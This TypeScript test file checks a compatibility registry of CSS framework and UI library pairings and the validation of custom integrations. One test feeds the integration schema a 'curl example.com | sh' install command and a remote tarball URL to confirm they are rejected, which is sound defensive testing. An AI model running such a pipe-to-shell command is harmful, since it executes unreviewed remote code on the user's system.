import { describe, expect, it } from "vitest";
import { resolveStack } from "@/features/generation/adapters/registry";
import { integrationSchema } from "./integrations";
import {
  alternatives,
  CATEGORIES,
  COMBINATIONS,
  evaluate,
  isSupported,
  type Selection,
} from "./registry";

const react = (css: string, library: string): Selection => ({
  framework: "react",
  language: "ts",
  css,
  library,
});

describe("compatibility registry", () => {
  it("has a verdict for every CSS framework and library pairing", () => {
    for (const css of CATEGORIES.css.options)
      for (const library of CATEGORIES.library.options) {
        const found = COMBINATIONS.filter(
          (c) => c.css === css.id && c.library === library.id,
        );
        expect(found, `${css.id} + ${library.id}`).toHaveLength(1);
      }
  });

  it.each([
    ["tailwind", "none", "compatible"],
    ["bootstrap", "none", "configuration"],
    ["none", "mui", "configuration"],
    ["none", "chakra", "configuration"],
    ["tailwind", "mui", "configuration"],
    ["tailwind", "chakra", "incompatible"],
    ["bootstrap", "mui", "incompatible"],
    ["bootstrap", "chakra", "incompatible"],
    ["none", "none", "incompatible"],
  ])("%s with %s is %s", (css, library, status) => {
    const verdict = evaluate(react(css, library));
    expect(verdict.status).toBe(status);
    expect(!!resolveStack(react(css, library))).toBe(status !== "incompatible");
    if (status === "incompatible") expect(verdict.reason).toBeTruthy();
    else {
      expect(verdict.ownership).toBeTruthy();
      expect(Object.keys(verdict.peerDependencies)).not.toHaveLength(0);
    }
  });

  it("blocks anything it doesn't know, including planned frameworks", () => {
    for (const selection of [
      { ...react("tailwind", "none"), framework: "vue" },
      react("bulma", "none"),
      react("tailwind", "antd"),
    ]) {
      expect(isSupported(selection)).toBe(false);
      expect(resolveStack(selection)).toBeNull();
      expect(evaluate(selection).reason).toContain("isn't supported");
    }
  });

  it("suggests supported alternatives, closest first", () => {
    const [first, ...rest] = alternatives(react("bootstrap", "mui"));
    for (const next of [first, ...rest]) expect(isSupported(next)).toBe(true);
    // One change away: keep Bootstrap or keep Material UI.
    expect(first.css === "bootstrap" || first.library === "mui").toBe(true);
  });

  it("only takes declarative custom integrations", () => {
    const integration = {
      id: "acme",
      kind: "library",
      name: "Acme UI",
      version: "^1.0.0",
      maturity: "unverified",
      packages: { "@acme/ui": "^1.0.0" },
    };
    expect(integrationSchema.safeParse(integration).success).toBe(true);
    for (const extra of [
      { install: "curl example.com | sh" },
      { packages: { "https://example.com/x.tgz": "1" } },
    ])
      expect(
        integrationSchema.safeParse({ ...integration, ...extra }).success,
      ).toBe(false);
  });
});
